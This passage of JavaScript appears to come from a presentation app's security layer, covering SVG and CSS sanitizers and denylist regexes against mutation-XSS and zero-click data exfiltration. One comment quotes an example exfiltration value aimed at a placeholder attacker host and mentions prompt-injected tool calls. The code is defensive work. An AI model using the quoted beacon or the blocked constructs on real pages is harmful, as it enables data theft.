    // The same backstop for the XML view. The HTML re-parse above is what the
    // render sink sees; the exporters and the data-URI image path hand the same
    // string to XML consumers, which resolve namespaces. Re-parse the output as
    // XML and require every element and attribute to pass the SAME decision the
    // walk applied (svgAttrKind), with every XLink href a same-document
    // reference under the standard prefix, and the XLink declaration on the
    // root only. Fails closed if serialization, or a future edit of the walk,
    // lets a prefix alias or a foreign namespace through. (v13.95)
    const xmlViewIsClean = (str) => {
      const d = new DOMParser().parseFromString(str, "image/svg+xml");
      if (d.querySelector("parsererror")) return false;
      for (const el of d.querySelectorAll("*")) {
        if (el.prefix || el.namespaceURI !== SVG_NS) return false;
        const tag = (el.localName || "").toLowerCase();
        for (const a of el.attributes) {
          const kind = svgAttrKind(a, tag);
          if (!kind) return false;
          if (a.namespaceURI === XLINK_NS && (a.name !== "xlink:href" || !a.value.startsWith("#"))) return false;
          if (a.name === "xmlns:xlink" && el !== d.documentElement) return false;
        }
      }
      return true;
    };
    const doc = new DOMParser().parseFromString(`<svg xmlns="http://www.w3.org/2000/svg">${raw}</svg>`, "image/svg+xml");
    const err = doc.querySelector("parsererror");
    if (err) return "";
    // xmlns:xlink declarations seen, and whether any XLink attribute was kept.
    // Every one of them is removed after the walk; the root of the output gets
    // the one declaration when a reference stays.
    const xlinkDecls = [];
    let xlinkKept = false;
    let elements = 0, kept = 0;
    const walk = (node) => {
      const children = Array.from(node.childNodes);
      for (const child of children) {
        // Keep only element (1) and text (3) nodes. Drop comment (8), CDATA (4) and
        // processing-instruction (7) nodes: they serialize literally (unescaped), so a
        // smuggled </style></title></text> inside CDATA breaks out of rawtext when the
        // serialized string is re-parsed as HTML by dangerouslySetInnerHTML (mutation XSS).
        if (child.nodeType !== 1 && child.nodeType !== 3) { child.remove(); continue; }
        if (child.nodeType === 1) {
          // Work bound (see MAX_ELEMENTS): reject the whole markup, caught below.
          if (++elements > MAX_ELEMENTS) throw new Error("svg: too many elements");
          const tag = child.localName.toLowerCase();
          // SECURITY (v12.54): allowlist — anything not explicitly known-safe is removed.
          // Replaces the previous SVG_BLOCKED_TAGS blocklist (inherently incomplete).
          if (!SVG_ALLOWED_TAGS.has(tag)) { child.remove(); continue; }
          // SECURITY (v13.19): namespace-validity invariant — defense in depth
          // against mutation-XSS by namespace confusion. We parse as
          // image/svg+xml, so every legitimately-allowed element lives in the SVG
          // namespace. An element bearing an allowlisted *name* but a non-SVG
          // namespaceURI (an HTML/MathML node smuggled through an integration
          // point, or a parser quirk) is exactly the construct that re-parses
          // differently at the HTML dangerouslySetInnerHTML sink. Drop anything
          // outside the SVG namespace. Mirrors DOMPurify's _checkValidNamespace.
          if (child.namespaceURI !== SVG_NS) { child.remove(); continue; }
          // A PREFIXED element in the SVG namespace is the element form of a
          // prefix alias: an XML consumer reads it as the allowlisted element,
          // the HTML sink reads the qualified name as an unknown one. The two
          // views must not differ, and no deck diagram needs a prefix on an
          // SVG element, so drop it with its subtree. (v13.95)
          if (child.prefix) { child.remove(); continue; }
          // Work bound (see MAX_ATTRS): no diagram element needs this many
          // attributes. Drop the element before the attribute pass looks at it.
          // The cheap test on the length comes first; the exact count then
          // reads at most MAX_ATTRS + MAX_ATTRS_OWN attributes.
          if (child.attributes.length > MAX_ATTRS + MAX_ATTRS_OWN) { child.remove(); continue; }
          if (child.attributes.length > MAX_ATTRS) {
            let counted = 0;
            for (const a of child.attributes) if (a.namespaceURI !== XMLNS_NS && svgAttrKind(a, tag) !== "nav") counted++;
            if (counted > MAX_ATTRS) { child.remove(); continue; }
          }
          // <style> is not in SVG_ALLOWED_TAGS (removed at the allowlist check
          // above) — an inline stylesheet is document-global, not SVG-scoped, so
          // it is dropped outright rather than filtered. isSvgStyleSafe still runs
          // on the inline style="" attribute and url-ref attrs (element-local reach)
          // in the attribute pass below.
          const attrs = Array.from(child.attributes);
          // Set by the href gate below, used after the loop: the kept XLink href
          // (at most one per element), and whether <a> kept an external link.
          let xlinkRef = null, external = false;
          for (const a of attrs) {
            const drop = () => child.removeAttributeNode(a);
            // SECURITY (v13.95): one decision per attribute, on namespace + LOCAL
            // name (svgAttrKind), and by allowlist. Every check below uses the
            // normalized `name`, so a prefixed spelling and the plain spelling of
            // the same attribute are always judged the same way, and an attribute
            // nobody listed is dropped here rather than surviving by default.
            const name = svgAttrKind(a, tag);
            if (!name) { drop(); continue; }
            if (name === "ns") { if (a.name === "xmlns:xlink") xlinkDecls.push([child, a]); continue; }
            // A deck-supplied target / rel never survives, whatever its value. The
            // constants are written after the loop, for an external link only.
            if (name === "nav") { drop(); continue; }
            // The checks from here to the href gate name attributes the allowlist
            // already excludes. They stay as a second layer (§0.2: a denylist only
            // on top of an allowlist) so that a later addition to
            // SVG_ALLOWED_ATTRS cannot re-admit one of these classes.
            if (name.startsWith("on")) { drop(); continue; }
            // UI-integrity (namespace forgery, §3.13): the app marks its own chrome
            // and export plumbing with data-* attributes and queries them. No deck
            // feature needs data-* in SVG, so drop every one.
            if (name.startsWith("data-")) { drop(); continue; }
            // UI-integrity (§3.15): class lets deck SVG opt into the app's global
            // stylesheet rules (hover transforms etc. on the root <svg>, which
            // SVG_ROOT_BLOCKED forbids as attributes). role / aria-* / tabindex /
            // autofocus let deck SVG take focus and pose as app widgets that the
            // keyboard handlers treat specially. No deck diagram needs them; paint
            // uses presentation attributes and refs use id, which stays.
            if (/^(?:class|role|tabindex|autofocus|aria-.*)$/.test(name)) { drop(); continue; }
            // Reserved host namespace (second layer; velaHostValue is the primary
            // control): the app's own `__vela` global names are never a diagram
            // reference, so an id there is dropped. Every other id stays, so
            // url(#id) / href="#id" references keep working.
            if (name === "id" && /^__vela/i.test(a.value)) { drop(); continue; }
            // src/srcset never appear on legitimate SVG elements (SVG uses href/
            // xlink:href), so they survive the SVG parse inert — but the sanitized
            // string is later parsed in an HTML context (dangerouslySetInnerHTML into a
            // <div>), where <image> is the HTML alias for <img> and src/srcset become a
            // zero-click external fetch on render. Strip them outright. (v12.62)
            if (name === "src" || name === "srcset") { drop(); continue; }
            // SECURITY: href, in no namespace or in the XLink namespace under ANY
            // prefix, is an ALLOWLIST with ONE URL gate. Entities are already
            // decoded by the parser.
            //  - A same-document "#fragment" reference is kept on every element.
            //    Leading control/whitespace (which a URL parser skips) is removed
            //    so the emitted value is the one that was judged.
            //  - <a href> = BUCKET B (click navigation): the canonical sanitizeUrl
            //    gate, the same one block.link uses — explicit absolute scheme
            //    from its allowlist, no backslash or schemeless-authority forms —
            //    and its canonical result is what is written back (§3.1). There is
            //    no second, weaker copy of that gate here (§0.4).
            //  - Every OTHER href (image/feImage/tref/altGlyph/…) = BUCKET A
            //    (auto-fetched on render): same-document #fragment ONLY — no
            //    external, no data:, no blob:. Vela decks load nothing external.
            //    An XLink href is held to this bar on <a> too. (v12.59, v13.95)
            if (name === "href") {
              const xlink = a.namespaceURI === XLINK_NS;
              const ref = a.value.replace(/^[\u0000-\u0020]+/, "");
              if (ref.startsWith("#")) {
                if (ref !== a.value) a.value = ref;
              } else if (tag === "a" && !xlink) {
                const safe = sanitizeUrl(a.value);
                if (!safe) { drop(); continue; }
                if (safe !== a.value) a.value = safe;
                external = true;
              } else { drop(); continue; }
              if (xlink) xlinkRef = a;
              continue;
            }
            // BUCKET A — CSS / presentation references that auto-fetch on render:
            // style="…" plus paint/filter/mask/marker/clip-path/cursor attributes.
            // isSvgStyleSafe allows only url(#fragment); rejects external url(),
            // image-set()/image()/cross-fade()/src() string sources, @import and CSS-
            // escape obfuscation. Supersedes the prior style-only js/data check. (v12.59)
            // style="" is a declaration LIST, so it takes the stricter gate, which
            // adds the property allowlist on top of that value filter. (v13.46)
            const cssOk = name === "style" ? (v) => isSvgInlineStyleSafe(v, tag) : isSvgStyleSafe;
            // SVG_URL_REF_ATTRS names the attributes that fetch TODAY. SVG 2 lets
            // more CSS properties be written as presentation attributes, so an
            // attribute named after a fetching CSS property (mask-image,
            // border-image, list-style-image, offset-path, shape-outside …) is
            // inert only until a browser starts honouring it — and then it is a
            // zero-click beacon that was never value-checked. Gate those by REUSING
            // the canonical CSS_PAINT_KEY/cssKeyStem predicate this file already
            // uses for the same question about sub-object keys, rather than
            // maintaining a second list that can drift from it. Real SVG attributes
            // whose stem collides (maskUnits, filterUnits, clipPathUnits …) carry
            // plain idents that the value filter passes untouched. (v13.46)
            // UI-integrity: `overflow` on an <svg> overrides the UA rule that clips a
            // viewport to its bounds, so a child with negative geometry or a
            // transform paints and hit-tests outside the deck's own box, over
            // sibling blocks and the branding layer. Strip it there. Inner
            // viewport-establishing elements keep it: <marker overflow="visible">
            // is the standard arrowhead idiom and cannot escape the root's clip.
            if (tag === "svg" && SVG_ROOT_BLOCKED.has(name)) { drop(); continue; }
            // pointer-events is named in isSvgStyleSafe's UI-integrity denylist but
            // was reachable as a presentation attribute — the same asymmetry the
            // property allowlist exists to remove. It makes an interceptor that
            // paints nothing at all (fill="none"/opacity:0) still take clicks, so
            // it amplifies any relocation primitive. Strip it in both spellings.
            if (name === "pointer-events") { drop(); continue; }
            const urlRefAttr = SVG_URL_REF_ATTRS.has(name) || CSS_PAINT_KEY.test(cssKeyStem(name));
            if (urlRefAttr && !cssOk(a.value)) { drop(); continue; }
          }
          if (xlinkRef) {
            // Re-emit under the standard prefix. No document-chosen alias
            // reaches the output, whatever prefix a serializer would pick on
            // its own. The binding is NOT declared here: one declaration per
            // element makes the output larger than the input by a factor, and
            // changes the attribute count that a second pass reads. The root
            // of the output gets the one declaration after the walk.
            if (xlinkRef.name !== "xlink:href") {
              const v = xlinkRef.value;
              child.removeAttributeNode(xlinkRef);
              child.setAttributeNS(XLINK_NS, "xlink:href", v);
            }
            xlinkKept = true;
          }
          // An external link opens in a new tab and gives the new page no handle
          // on this one. Without the constant target, a click replaces the app
          // page itself. These are our values, never the deck's (see "nav").
          if (external) { child.setAttribute("target", "_blank"); child.setAttribute("rel", "noopener noreferrer"); }
          kept++;
          walk(child);
        }
      }
    };
    const root = doc.documentElement;
    walk(root);
    const top = Array.from(root.children);
    const outEl = (top.length === 1 && (top[0].localName || "").toLowerCase() === "svg") ? top[0] : root;
    // ONE canonical XLink binding: no declaration on any descendant (the walk
    // kept only standard ones, so nothing between the root and a reference can
    // bind the prefix to another namespace), and the standard declaration on
    // the root of the output when a reference stays. It is put where a parse of
    // the output lists it — with the declarations, before the other attributes,
    // after the default one — so the attribute order of the output is the
    // order a second pass reads, and pass 2 returns pass 1. (The rebuild
    // handles one element, of at most MAX_ATTRS + MAX_ATTRS_OWN attributes.)
    for (const [el, decl] of xlinkDecls) el.removeAttributeNode(decl);
    if (xlinkKept) {
      const rest = Array.from(outEl.attributes);
      for (let i = rest.length - 1; i >= 0; i--) outEl.removeAttributeNode(rest[i]);
      for (const r of rest) if (r.name === "xmlns") outEl.setAttributeNodeNS(r);
      outEl.setAttributeNS(XMLNS_NS, "xmlns:xlink", XLINK_NS);
      for (const r of rest) if (r.name !== "xmlns") outEl.setAttributeNodeNS(r);
    }
    // The sanitized markup is injected via dangerouslySetInnerHTML into an HTML
    // <div>. If the returned string is not SVG-scoped at the top level, the HTML
    // parser runs in HTML insertion mode, where <image> is the spec alias for <img>
    // (and other SVG tags can HTML-alias) — turning deck-supplied content into a
    // zero-click outbound fetch even after attribute filtering. A deck that supplied
    // its own single <svg> root is returned verbatim (renders unchanged); anything
    // else keeps our <svg> wrapper so the sink always parses it in SVG foreign-content
    // scope, neutralizing HTML-aliasing for the whole tag class. (v12.62)
    if (!root.innerHTML.trim()) return "";
    // The emitted wrapper is an element that a second pass counts.
    if (outEl === root && kept + 1 > MAX_ELEMENTS) return "";
    const out = outEl === root ? root.outerHTML : top[0].outerHTML;
    // Output-side work bound (see PROPERTY above): fail closed before the two
    // output checks parse the string and before a caller encodes it.
    if (overTextBounds(out)) return "";
    // Defense in depth: reject the whole payload if an HTML re-parse would expose
    // script/handlers the SVG parse hid (mutation-XSS backstop, v13.19), or if
    // the XML view of the output does not hold the attribute invariant (v13.95).
    return outputIsClean(out) && xmlViewIsClean(out) ? out : "";
  } catch (_) { return ""; }
}

// Inline data: images for image-block src / slide bgImage / branding logo.
// Raster types are inert in an <img>. data:image/svg+xml is LIVE SVG — the same
// markup the dedicated svg block routes through sanitizeSvgMarkup — so it gets
// the identical decode -> sanitize -> re-encode treatment here rather than
// relying on the browser's <img> SVG sandbox (the only thing that stops a deck
// SVG's external <image>/<style url()> from firing in a non-sandboxed context
// such as the local dev server / a desktop webview). Non-image data: types are
// dropped (a stricter, consistent allowlist than the prior data:-only logo rule).
// Raster branch is END-ANCHORED to a pure base64 payload: a prefix-only test let
// arbitrary trailing bytes ride along on the value, which then broke out of an
// unquoted CSS url() at a background sink. Anchoring to `;base64,<base64>$` means
// nothing can follow the image data, so the validated string is safe to return
// as-is. (The bare `data:image/<t>,<raw>` form is intentionally no longer accepted
// here — real decks always use base64; the raw form was the risky path.)
const SAFE_RASTER_DATA_IMAGE = /^data:image\/(?:png|jpe?g|gif|webp|avif|bmp);base64,[A-Za-z0-9+/]+={0,2}$/i;
function sanitizeImageDataUri(s) {
  if (typeof s !== "string" || !s) return "";
  if (SAFE_RASTER_DATA_IMAGE.test(s)) return s;
  const m = /^data:image\/svg\+xml([^,]*)?,/i.exec(s);
  if (!m) return "";
  const meta = m[1] || "";
  let markup;
  try {
    markup = /;base64/i.test(meta) ? atob(s.slice(m[0].length)) : decodeURIComponent(s.slice(m[0].length));
  } catch (_) { return ""; }
  const clean = sanitizeSvgMarkup(markup);
  if (!clean || !/<svg[\s>]/i.test(clean)) return "";
  return "data:image/svg+xml," + encodeURIComponent(clean);
}

// SECURITY (audit 2025-05, H2): block.style was previously typecheck-only,
// which let a deck (or a Vera prompt-injected tool call) ship CSS values
// like `backgroundImage: url('https://attacker/?d=...')`. Inline styles
// fire an outbound GET on every render with no CSP backstop inside the
// artifact srcdoc — a zero-click data-exfil channel. We now apply both an
// allowlist of safe CSS keys (text/layout/color, no image-loading) AND a
// value filter that rejects url() / expression() / any string-source CSS
// function (image-set()/image()/cross-fade()/src(), name-agnostic) / bare
// scheme / @import / CSS escapes / angle brackets, even on allowlisted keys.
// This is the single canonical CSS external-load/breakout value filter — it is
// reused by scrubColorFields() for the slide/block color scalars, so the two
// surfaces can never drift apart. (SVG CSS uses isSvgStyleSafe() instead, which
// is deliberately distinct: it must ALLOW same-document url(#fragment) paint
// servers, which have no meaning — and so stay rejected — here.)
const SAFE_STYLE_KEYS = new Set([
  // text
  "color", "fontWeight", "fontStyle", "fontSize", "fontFamily",
  "letterSpacing", "lineHeight", "textAlign", "textTransform",
  "textDecoration", "whiteSpace", "wordBreak", "overflowWrap",
  // layout
  "display", "flexDirection", "alignItems", "justifyContent", "gap",
  "padding", "paddingTop", "paddingRight", "paddingBottom", "paddingLeft",
  "margin", "marginTop", "marginRight", "marginBottom", "marginLeft",
  "width", "height", "minWidth", "minHeight", "maxWidth", "maxHeight",
  "boxSizing", "flex", "flexGrow", "flexShrink", "flexBasis", "flexWrap",
  "gridTemplateColumns", "gridTemplateRows", "gridColumn", "gridRow",
  // box
  "backgroundColor", "borderRadius",
  "borderTop", "borderRight", "borderBottom", "borderLeft",
  "borderColor", "borderStyle", "borderWidth",
  "boxShadow", "opacity",
]);
// Trailing `\/\*` rejects any CSS comment: CSS allows a comment (not just the
// `\s*` whitespace this regex's fnStr clause assumes) as a token separator between
// a function name and its '('/quoted argument, which could otherwise split the
// token and let a string-source URL slip past the function-string and `://` checks
// — a zero-click exfil beacon on render. Color/gradient/layout values never contain
// a comment; reject outright (pairs with the same reject in isSvgStyleSafe).
// The trailing `var\(` reject is the same indirection defence isSvgStyleSafe
// carries: a custom property is an untyped token bag substituted at
// computed-value time, i.e. AFTER every lexical check in this regex has run, so
// var() can re-assemble a rejected primitive out of pieces none of these
// alternatives match. Deck colour/gradient/layout values never reference one.
// CSS_FETCH_SCHEME is APPENDED rather than re-spelled here: `:\/\/` alone misses
// an authority written without its slashes, and that pattern must stay identical
// on both CSS surfaces — two hand-maintained copies of a scheme list is exactly
// how the earlier filters drifted apart. (v13.46)
const STYLE_VALUE_REJECT = new RegExp(/url\s*\(|expression\s*\(|@import|:\/\/|[a-z][\w-]*\s*\(\s*['"]|<|\\|\/\*|(?:var|attr|env)\s*\(/.source + "|" + CSS_FETCH_SCHEME.source, "i");
function sanitizeStyle(style) {
  if (!style || typeof style !== "object" || Array.isArray(style)) return undefined;
  const out = {};
  for (const k of Object.keys(style)) {
    if (!SAFE_STYLE_KEYS.has(k)) continue;
    const v = style[k];
    if (typeof v === "number" && Number.isFinite(v)) { out[k] = v; continue; }
    if (typeof v === "string") {
      if (v.length > 200) continue;
      if (STYLE_VALUE_REJECT.test(v)) continue;
      out[k] = v;
    }
  }
  return out;
}

// Slide- and block-level color/background scalars (bg, color, accent, border,
// dotColor, headerBg, trackColor, cell.bg …) are written straight into inline
// CSS — `background`, `background-image`, `color`, `border`, `fill` — at render
// (e.g. backgroundImage = `url(${slide.bgImage})`). Unlike block.style they never
// passed through sanitizeStyle, so a value like `url(https://x)` fired a
// zero-click outbound GET on render (CSS auto-load exfil beacon — same class as
// the SVG/img holes closed in v12.59, different surface). Vela decks load NOTHING
// external: legit values here are colors and gradients, which need no url(), no
// quoted string-source function (image()/image-set()/cross-fade()/src()), and no
// bare URL. Reuse the canonical STYLE_VALUE_REJECT (defined above) so this surface
// and block.style share ONE filter and can't drift apart. bgImage (a background
// *image*) is clamped to data:image/* separately, like the image block / logo.
const CSS_COLOR_KEY = /^(bg|color|accent|fill|stroke|border)$|(Color|Bg|Border|Gradient|Fill|Stroke)$/;
// Shared body for all three key-pattern scrubbers below: a KEY that names a CSS
// property must carry a STRING or a finite NUMBER — any other shape is
// out-of-schema for a CSS scalar and is DELETED, never passed through. This is
// the fail-CLOSED contract: "produce a value of the declared type, or nothing".
// A matched key whose value is a string still runs the dangerous-primitive/length
// check below; a finite number is inherently safe (it can never carry a `url(`
// token) and is let through unchanged — several of these SAME key names
// (block.gap/height/spacing/maxWidth, slide.gap pre-clamped by
// SLIDE_NUMERIC_BOUNDS) are legitimately plain numeric px values, mirroring how
// sanitizeStyle's own numeric branch already treats style numbers. Every OTHER
// non-string shape (array, boxed String, {toString}/{valueOf} object, boolean,
// NaN/Infinity, plain object) is deleted outright, because every one of those
// shapes reaches the same raw CSS sink downstream (React coerces a non-string,
// non-number style value with `'' + value`, running any custom toString/valueOf)
// and the denylist regex below only inspects real strings.
// Previously a non-string on a matched key was skipped (`continue`), which let
// an array/object payload on an allowlisted key (bg, bgGradient, …) ride through
// untouched into `style.background`, a zero-click CSS exfil beacon on render —
// the denylist was never even consulted for that shape. Inverting the skip into
// a delete (while still admitting the one other genuinely-safe primitive type)
// closes the whole family in one place: it cannot matter what future non-string,
// non-number shape an attacker invents, only string/number values ever reach
// render. One value filter, three key patterns — so the surfaces cannot drift
// apart as they did when each carried its own copy. (v13.26)
function scrubCssFields(obj, keyMatches) {
  if (!obj || typeof obj !== "object") return;
  for (const k of Object.keys(obj)) {
    if (!keyMatches(k)) continue;
    const v = obj[k];
    if (typeof v === "number") { if (!Number.isFinite(v)) delete obj[k]; continue; }
    if (typeof v !== "string") { delete obj[k]; continue; }
    if (v.length > 500 || STYLE_VALUE_REJECT.test(v)) delete obj[k];
  }
}
function scrubColorFields(obj) {
  scrubCssFields(obj, (k) => CSS_COLOR_KEY.test(k));
}

// Companion to scrubColorFields for the non-color LAYOUT/SIZING scalars that a
// few block renderers spread raw into inline style (e.g. grid cell padding /
// borderRadius, svg/heading/text maxWidth, gap, spacing). These reach CSS
// properties that don't accept a url()/image source, so they are not a live
// auto-load sink today — but scrub the same primitives anyway so a future
// renderer change can't promote one into a leak. Legitimate values ("12px",
// "100%", "16px 20px", "calc(100% - 8px)") never match STYLE_VALUE_REJECT, so
// this is feature-transparent. (v12.71)
const CSS_LAYOUT_KEY = /^(padding|margin|gap|spacing|borderRadius|borderWidth|maxWidth|maxHeight|minWidth|minHeight|width|height|inset|top|left|right|bottom)$/;
function scrubLayoutFields(obj) {
  scrubCssFields(obj, (k) => CSS_LAYOUT_KEY.test(k));
}

// SECURITY (sub-object PAINT keys): CSS_COLOR_KEY keys off the names Vela's own
// schema uses, which is sound for the allowlisted top-level slide/block objects
// — a key outside the allowlist cannot exist there at all. Raw-spread SUB-objects
// keep whatever key a deck invents, so they additionally need the CSS property
// families that FETCH: background / mask / filter / cursor and friends, where
// url() is the canonical auto-load channel. Matched on a normalized stem
// (lowercased, letters only, vendor prefix dropped) so background-image,
// backgroundImage, bgImage and WebkitMaskImage all reduce to one test.
//
// Applied ONLY through scrubSubObject, never at the top level: `bgImage` is a
// real slide field carrying a long data: URI that sanitizeSlide validates on its
// own, so pattern-scrubbing it here would strip legitimate slide backgrounds.
// `content` is deliberately absent — it is a documented TEXT field
// (SAFE_BLOCK_KEYS), not a CSS sink, and prose may legitimately carry a URL. (v13.25)
const CSS_PAINT_KEY = /^(bg|background|mask|filter|backdropfilter|clippath|cursor|liststyle|borderimage|shapeoutside|offsetpath|boxshadow|textshadow|behavior|binding)/;
const cssKeyStem = (k) => k.toLowerCase().replace(/[^a-z]/g, "").replace(/^(webkit|moz|ms|epub)/, "");
function scrubPaintFields(obj) {
  scrubCssFields(obj, (k) => CSS_PAINT_KEY.test(cssKeyStem(k)));
}

// VELA:DEV-ONLY:BEGIN
// SECURITY (test surface): the SINGLE gate for every in-app test affordance —
// the window hooks (part-app.jsx), the headless battery entry point and its
// Ctrl+Alt+T / custom-event triggers (part-uitest.jsx), and the render battery
// (part-test.jsx). Test code installs only in local/desktop mode, or when a
// harness opts in by setting window.__velaTestMode BEFORE boot (vela-drive.js
// does this via addInitScript). A hosted artifact satisfies neither, so no
// panel mounts, no listener or keyboard shortcut is registered, and no global
// is written — there is nothing left to reach.
//
// ONE predicate on purpose: three hand-copied conditions is exactly how the
// scrubber surfaces drifted apart. Every caller sits inside a DEV-ONLY fence,
// so `concat.py --release` removes the gate and its callers together and the
// release bundle carries no reference to the test-mode flag at all. (v13.25)
function velaTestSurfaceEnabled() {
  // window.__velaTestMode — read through velaHostValue: only a real `true` opts in.
  return !!(VELA_LOCAL_MODE || velaHostValue("__velaTestMode", "boolean") === true);
}
// VELA:DEV-ONLY:END

// SECURITY (deck sub-object ingress): the top-level slide/block objects are
// rebuilt from a hardcoded key ALLOWLIST, but their nested SUB-OBJECTS — list
// `items`, grid cells (`cell`), matrix `quadrants`, comparison sides and their
// nested points — are copied by raw object spread and therefore keep arbitrary
// keys. Their safety rests on the pattern scrubbers, so run those on EVERY
// nested object (not just the first level) and additionally drop the reserved
// `_`-prefixed private namespace so a deck cannot forge a renderer-private flag
// on a sub-object either. We deliberately do NOT allowlist sub-object keys: the
// ~14 item shapes read wildly different key sets (see the renderer inventory),
// so an allowlist risks silently dropping a legitimate rendered key. The
// scrubbers only delete a color/layout/style VALUE that is dangerous, never a
// renderer key, so this closes the surface without a rendering blast radius.
// The cap FAILS CLOSED: at the limit the over-deep subtree is DELETED, never
// returned unvisited. A depth guard that simply `return`s hands the attacker the
// switch — nesting one level past the cap is all it takes to opt out of the very
// scrubbers this function exists to guarantee, which is the classic
// strip-and-return recursive-filter bypass. Dropping instead keeps the invariant
// the callers rely on: every object still present here has been scrubbed. The
// sibling caps in this file (MAX_BLOCK_DEPTH, the breadth slices) drop too, and
// renderers read sub-objects at depth 1–3, so the limit is unreachable by real
// authored content.
//
// BUDGET: this counts SUB-OBJECT hops, not block levels, and a legitimately
// nested grid spends ~4 per block level (items array → cell → blocks array →
// block). MAX_BLOCK_DEPTH already caps block nesting and fails closed, so the
// real ceiling for authored content is ~4×MAX_BLOCK_DEPTH; the value below
// clears that with headroom while still bounding recursion. Sizing it to the
// renderer read-depth instead would truncate valid deeply-gridded decks — the
// guard must fail closed on hostile input without eating real content. (v13.25)
const MAX_SUBOBJECT_DEPTH = 32;
function scrubSubObject(obj, depth = 0) {
  if (!obj || typeof obj !== "object") return;
  if (Array.isArray(obj)) {
    if (depth >= MAX_SUBOBJECT_DEPTH) { obj.length = 0; return; }
    for (const el of obj) scrubSubObject(el, depth + 1);
    return;
  }
  // Drop the reserved renderer-private namespace: internal flags are set by our
  // own code AFTER sanitization, never carried in from a deck.
  // Drop `--`-prefixed keys for the mirror-image reason: sub-objects keep whatever
  // key a deck invents, and a `--x` key spread into a style object would DECLARE a
  // CSS custom property — the token-bag store whose var() load the value filters
  // reject. No renderer reads such a key, so this costs nothing and keeps the
  // store closed structurally rather than relying on no future spread appearing.
  for (const k of Object.keys(obj)) {
    if (k.charCodeAt(0) === 95 /* "_" */) delete obj[k];
    else if (k.charCodeAt(0) === 45 && k.charCodeAt(1) === 45 /* "--" */) delete obj[k];
  }
  if ("style" in obj) {
    const s = sanitizeStyle(obj.style);
    if (s && Object.keys(s).length) obj.style = s; else delete obj.style;
  }
  scrubColorFields(obj);
  scrubPaintFields(obj);
  scrubLayoutFields(obj);
  for (const k of Object.keys(obj)) {
    const v = obj[k];
    if (!v || typeof v !== "object") continue;
    if (depth >= MAX_SUBOBJECT_DEPTH) delete obj[k];
    else scrubSubObject(v, depth + 1);
  }
}

// CSS-context output encoders for deck values interpolated into inline CSS at
// render (a `url(...)` position or a bare color token). The value-level allowlists
// above decide WHAT is allowed; these ensure a value cannot break out of its CSS
// context — defense-in-depth so any future/missed value still can't append a second
// (external) background layer. cssUrl quotes + escapes so the value stays a single
// url() string; cssColor passes only a strict color token (else empty, caller falls
// back to a default).
// cssUrl is an ENCODER, not a URL validator: quoting keeps a value from appending a
// second background layer, but a well-formed absolute URL survives quoting intact,
// so callers must still validate what they pass (its one caller clamps to
// data:image/* via sanitizeImageDataUri). Because the helper table points future
// authors here for any url() position, it also FAILS CLOSED on a fetching scheme —
// one unvalidated caller must not become a zero-click beacon. data: is unaffected
// (CSS_FETCH_SCHEME lists only schemes that reach the network). (v13.46)
function cssUrl(u) {
  const s = deckText(u);
  if (CSS_FETCH_SCHEME.test(s)) return 'url("")';
  return 'url("' + s.replace(/[\\"]/g, "\\$&").replace(/[\n\r\f]/g, "") + '")';
}
const CSS_COLOR_OK = /^#[0-9a-f]{3,8}$|^(?:rgb|rgba|hsl|hsla)\([0-9.,%\s/]+\)$|^[a-z]+$/i;
// Fail-closed on TYPE first (v13.26): `String(c)` coerces ANY shape to a string
// before the allowlist test, and a single-element array (`String(["red"])` ===
// "red") or a {toString}/{valueOf} gadget would satisfy CSS_COLOR_OK exactly
// the way a plain string would — the same type-confusion root cause as F-1,
// just re-entering through the encoder instead of the scrubber. Reject any
// non-string outright so this defense-in-depth gate can't be bypassed by shape.
function cssColor(c) {
  if (typeof c !== "string") return "";
  const v = c.trim();
  return (CSS_COLOR_OK.test(v) && !/url\(|\/\*|[<>]/i.test(v)) ? v : "";
}
// cssColor has no gradient-function alternative (a gradient is legitimately its
// own grammar, not a color token), so slide.bgGradient needs a sibling encoder
// rather than a weakened cssColor. Structural allowlist: only the three gradient
// function names, only the charset a color-stop list can legitimately contain
// (hex/rgb/hsl color tokens, numbers, %, deg, commas, the "to"/"at"/side/corner/
// shape keywords, nested parens for rgba(...) stops). That charset alone still
// contains every letter, so `url(` or `expression(` would satisfy it — the
// canonical STYLE_VALUE_REJECT denylist (shared with scrubCssFields) is the
// actual gate against those; the structural allowlist's job is only to reject
// stray punctuation (quotes, semicolons, braces, backslashes) a fetching/
// breakout primitive would need but a real gradient never does. (v13.26)
const CSS_GRADIENT_OK = /^(?:repeating-)?(?:linear|radial|conic)-gradient\([a-zA-Z0-9#.,%\s()-]*\)$/;
// Fail-closed on TYPE first — see cssColor above for why: a coercing `String(g)`
// would let a single-element array or {toString} gadget satisfy the structural
// allowlist exactly like a real string does. (v13.26)
function cssGradient(g) {
  if (typeof g !== "string") return "";
  const v = g.trim();
  if (!v || v.length > 500) return "";
  return (CSS_GRADIENT_OK.test(v) && !STYLE_VALUE_REJECT.test(v)) ? v : "";
}

// ━━━ Deck theme: tokens + fonts ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// deck.theme  = { id?, tokens?: { bg, fg, muted, accent, accent2, line },
//                 fonts?: { display, body, mono } }
// slide.theme = the same shape, any subset: a per-slide override that is merged
// over deck.theme (resolveSlideTheme). The slide's own bg / color / mutedColor /
// accent still win over both, so a deck from before themes looks the same.
// SECURITY: a token is a hex colour only (#rgb or #rrggbb), stored as lower-case
// #rrggbb. It never holds a function, a keyword or url(, and renderers can add
// a hex alpha suffix to it (accent + "18") safely. A font is an id from
// THEME_FONT_STACKS: the CSS font-family stack is code-authored, so no deck
// string reaches a font sink. The web fonts come from the ONE constant @import
// in getCss() (it lists every family below); no fetch depends on the deck.
const THEME_TOKEN_KEYS = ["bg", "fg", "muted", "accent", "accent2", "line"];
const THEME_FONT_ROLES = ["display", "body", "mono"];
const THEME_FONT_STACKS = new Map([
  ["sora", "'Sora', sans-serif"],
  ["dm-sans", "'DM Sans', sans-serif"],
  ["space-mono", "'Space Mono', monospace"],
  ["inter", "'Inter', system-ui, sans-serif"],
  ["plus-jakarta", "'Plus Jakarta Sans', 'DM Sans', sans-serif"],
  ["space-grotesk", "'Space Grotesk', 'DM Sans', sans-serif"],
  ["fraunces", "'Fraunces', Georgia, serif"],
  ["jetbrains-mono", "'JetBrains Mono', 'Space Mono', monospace"],
  ["system-sans", "system-ui, -apple-system, 'Segoe UI', Roboto, sans-serif"],
  ["serif", "Georgia, 'Times New Roman', serif"],
  ["system-mono", "ui-monospace, Menlo, Consolas, monospace"],
]);
// deck.theme.id: one of the v1 presets only (spec §3). A label today; the
// preset token tables come in a later slice.
const THEME_PRESET_IDS = new Set(["agentia", "editorial", "health", "pop", "light", "dark"]);
